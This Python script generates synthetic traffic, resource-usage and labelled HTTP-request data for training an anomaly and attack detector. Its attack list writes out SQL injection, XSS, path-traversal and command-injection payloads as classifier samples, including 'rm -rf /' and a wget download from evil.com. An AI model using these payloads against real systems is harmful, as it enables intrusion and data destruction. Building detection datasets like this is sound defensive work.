"""
synthetic_data.py — Generates realistic synthetic data for ML model training.

Produces:
- traffic.csv: Hourly request rates with daily/weekly seasonality + anomalies
- attacks.csv: HTTP request payloads with attack/benign labels
- resources.csv: CPU/RAM/disk usage over time with saturation events

No real data needed. Patterns are engineered to match production VPS behavior.
"""

import numpy as np
import pandas as pd
import os
from datetime import datetime, timedelta

np.random.seed(42)

DATA_DIR = os.path.join(os.path.dirname(__file__), "..", "data")
os.makedirs(DATA_DIR, exist_ok=True)


def generate_traffic_data(days: int = 90, samples_per_day: int = 24) -> pd.DataFrame:
    """
    Generate hourly traffic data with:
    - Daily seasonality (peak at 2pm, trough at 4am)
    - Weekly seasonality (weekends lower)
    - Random noise (10% coefficient of variation)
    - Occasional spikes (DDoS or viral event)
    - Gradual growth trend (+0.1% per day)

    Returns DataFrame with columns: timestamp, requests_per_min, cpu_pct, ram_pct, latency_p99_ms
    """
    n = days * samples_per_day
    hours = np.arange(n)
    timestamps = [datetime(2025, 1, 1) + timedelta(hours=int(h)) for h in hours]

    # Base load with daily seasonality: sine wave with peak at hour 14
    hour_of_day = hours % 24
    daily_pattern = 0.4 + 0.6 * np.sin(np.pi * (hour_of_day - 2) / 12)  # 0.4 to 1.0
    daily_pattern = np.clip(daily_pattern, 0.0, 1.0)

    # Weekly seasonality: weekends at 60% of weekday
    day_of_week = (hours // 24) % 7
    weekly_pattern = np.where(day_of_week >= 5, 0.6, 1.0)

    # Growth trend
    trend = 1.0 + 0.001 * (hours / 24)

    # Base request rate: 50 req/min average
    base_rate = 50.0
    requests_per_min = base_rate * daily_pattern * weekly_pattern * trend

    # Add noise (CV=10%)
    noise = np.random.normal(1.0, 0.1, n)
    requests_per_min *= noise

    # Add occasional spikes (2% of samples are 3-10x normal)
    spike_mask = np.random.random(n) < 0.02
    spike_mult = np.random.uniform(3.0, 10.0, n) * spike_mask
    requests_per_min = requests_per_min * (1.0 + spike_mult - spike_mask)  # replace, not multiply

    # CPU tracks request rate with lag + noise
    cpu_pct = 20.0 + 50.0 * (requests_per_min / requests_per_min.max())
    cpu_noise = np.random.normal(0, 3.0, n)
    cpu_pct = np.clip(cpu_pct + cpu_noise, 5.0, 100.0)

    # RAM follows slower pattern (high correlation with requests but smoothed)
    ram_pct = 30.0 + 30.0 * (requests_per_min / requests_per_min.max())
    ram_noise = np.random.normal(0, 2.0, n)
    # Smooth RAM (moving average of 6 hours)
    ram_smooth = pd.Series(ram_pct).rolling(window=6, min_periods=1).mean().values
    ram_pct = np.clip(ram_smooth + ram_noise, 10.0, 100.0)

    # Latency increases non-linearly with load
    latency_p99_ms = 50.0 + 200.0 * ((cpu_pct - 20.0) / 80.0) ** 2
    latency_noise = np.random.lognormal(0, 0.3, n)
    latency_p99_ms = np.clip(latency_p99_ms * latency_noise, 10.0, 5000.0)

    df = pd.DataFrame({
        "timestamp": timestamps[:n],
        "requests_per_min": np.round(requests_per_min, 1),
        "cpu_pct": np.round(cpu_pct, 1),
        "ram_pct": np.round(ram_pct, 1),
        "latency_p99_ms": np.round(latency_p99_ms, 1),
    })
    return df


def generate_attack_data(n_samples: int = 10000) -> pd.DataFrame:
    """
    Generate HTTP request data with attack/benign labels.

    Attack patterns include:
    - SQL injection: ' OR 1=1--, UNION SELECT, etc.
    - XSS: <script>alert(1)</script>, etc.
    - Path traversal: ../../../etc/passwd
    - Command injection: ; rm -rf /, | cat /etc/passwd
    - Normal: regular GET/POST requests

    Returns DataFrame with columns: request, label (0=benign, 1=attack), attack_type
    """
    benign_patterns = [
        "GET /index.html HTTP/1.1",
        "POST /api/login HTTP/1.1\nusername=john&password=secret123",
        "GET /products?id=42 HTTP/1.1",
        "GET /search?q=laptop+computer HTTP/1.1",
        "POST /api/order HTTP/1.1\nitem_id=100&quantity=2",
        "GET /about.html HTTP/1.1",
        "GET /contact HTTP/1.1",
        "POST /api/comment HTTP/1.1\ntext=Great+product!&rating=5",
        "GET /blog/post-1 HTTP/1.1",
        "GET /images/logo.png HTTP/1.1",
        "POST /api/signup HTTP/1.1\nemail=user@example.com&pass=s3cur3",
        "GET /api/profile?id=123 HTTP/1.1",
        "GET /css/style.css HTTP/1.1",
        "POST /api/logout HTTP/1.1",
        "GET /favicon.ico HTTP/1.1",
    ]

    sql_injection = [
        "GET /products?id=1'+OR+'1'%3D'1 HTTP/1.1",
        "GET /products?id=1+UNION+SELECT+*+FROM+users HTTP/1.1",
        "POST /api/login HTTP/1.1\nusername=admin'--&password=x",
        "GET /search?q=';+DROP+TABLE+users;-- HTTP/1.1",
        "POST /api/order HTTP/1.1\nitem_id=1;+SELECT+*+FROM+credit_cards",
        "GET /products?id=1+AND+1%3D(SELECT+COUNT(*)+FROM+sys.tables) HTTP/1.1",
        "POST /api/comment HTTP/1.1\ntext='+OR+1%3D1+--",
    ]

    xss_patterns = [
        "GET /search?q=<script>alert('XSS')</script> HTTP/1.1",
        "POST /api/comment HTTP/1.1\ntext=<script>document.cookie</script>",
        "GET /products?id=<img+src=x+onerror=alert(1)> HTTP/1.1",
        "POST /api/profile HTTP/1.1\nbio=<svg+onload=alert(1)>",
        "GET /search?q=';alert(1);// HTTP/1.1",
        "POST /api/order HTTP/1.1\nnote=<iframe+src=javascript:alert(1)>",
    ]

    path_traversal = [
        "GET /../../../etc/passwd HTTP/1.1",
        "GET /images/..%2F..%2F..%2Fetc/shadow HTTP/1.1",
        "GET /api/../../../etc/nginx/nginx.conf HTTP/1.1",
        "POST /api/upload?file=../../etc/crontab HTTP/1.1",
    ]

    cmd_injection = [
        "GET /cgi-bin/;cat+/etc/passwd HTTP/1.1",
        "POST /api/ping HTTP/1.1\nhost=8.8.8.8;+rm+-rf+/",
        "GET /exec?cmd=id HTTP/1.1",
        "POST /api/config HTTP/1.1\ncmd=wget+http://evil.com/malware",
    ]

    all_attacks = []
    all_attack_types = []

    for s in sql_injection:
        all_attacks.append(s)
        all_attack_types.append("sqli")
    for x in xss_patterns:
        all_attacks.append(x)
        all_attack_types.append("xss")
    for p in path_traversal:
        all_attacks.append(p)
        all_attack_types.append("path_traversal")
    for c in cmd_injection:
        all_attacks.append(c)
        all_attack_types.append("cmd_injection")

    # Generate with random variations
    records = []
    n_benign = int(n_samples * 0.7)
    n_attack = n_samples - n_benign

    for _ in range(n_benign):
        idx = np.random.randint(len(benign_patterns))
        records.append({
            "request": benign_patterns[idx],
            "label": 0,
            "attack_type": "none",
        })

    for _ in range(n_attack):
        idx = np.random.randint(len(all_attacks))
        records.append({
            "request": all_attacks[idx],
            "label": 1,
            "attack_type": all_attack_types[idx % len(all_attack_types)],
        })

    # Shuffle
    np.random.shuffle(records)
    df = pd.DataFrame(records)
    return df


def generate_resource_data(days: int = 60, interval_min: int = 5) -> pd.DataFrame:
    """
    Generate resource usage data for CPU/RAM/disk prediction.

    Has realistic patterns:
    - Gradual memory leak (0.5% per day)
    - Disk usage growth (log)
    - CPU spikes correlated with traffic
    """
    n = days * 24 * 60 // interval_min
    hours = np.arange(n) * interval_min / 60.0

    timestamps = [datetime(2025, 1, 1) + timedelta(hours=int(h)) for h in hours]

    # CPU: base 30% + daily pattern + noise
    hour_of_day = np.array([t.hour for t in timestamps])
    cpu_daily = 30 + 40 * np.sin(np.pi * (hour_of_day - 2) / 12)
    cpu_noise = np.random.normal(0, 5, n)
    cpu_pct = np.clip(cpu_daily + cpu_noise, 5, 100)

    # RAM: base 40% + leak 0.5%/day + noise
    ram_base = 40.0 + 0.5 * (hours / 24)
    ram_noise = np.random.normal(0, 2, n)
    ram_pct = np.clip(ram_base + ram_noise, 20, 100)

    # Disk: log growth + jumps
    disk_base = 30.0 + 20.0 * np.log1p(hours / 24) / np.log1p(30)
    disk_noise = np.random.normal(0, 1, n)
    disk_pct = np.clip(disk_base + disk_noise, 10, 100)

    # Active connections: correlated with traffic
    conns = (50 + 200 * np.sin(np.pi * (hour_of_day - 2) / 12)).astype(int)
    conn_noise = np.random.poisson(20, n)
    conns = conns + conn_noise
    conns = np.clip(conns, 5, 1000)

    df = pd.DataFrame({
        "timestamp": timestamps,
        "cpu_pct": np.round(cpu_pct, 1),
        "ram_pct": np.round(ram_pct, 1),
        "disk_pct": np.round(disk_pct, 1),
        "active_connections": conns,
    })
    return df


def generate_all():
    """Generate all datasets."""
    print("Generating traffic data (90 days, hourly)...")
    traffic = generate_traffic_data(days=90)
    traffic.to_csv(os.path.join(DATA_DIR, "traffic.csv"), index=False)
    print(f"  -> {len(traffic)} rows")

    print("Generating attack data (10,000 samples)...")
    attacks = generate_attack_data(10000)
    attacks.to_csv(os.path.join(DATA_DIR, "attacks.csv"), index=False)
    print(f"  -> {len(attacks)} rows ({attacks['label'].sum()} attacks, {len(attacks) - attacks['label'].sum()} benign)")

    print("Generating resource data (60 days, 5min interval)...")
    resources = generate_resource_data(days=60)
    resources.to_csv(os.path.join(DATA_DIR, "resources.csv"), index=False)
    print(f"  -> {len(resources)} rows")

    print("[OK] All synthetic data generated in ml-engine/data/")


if __name__ == "__main__":
    generate_all()
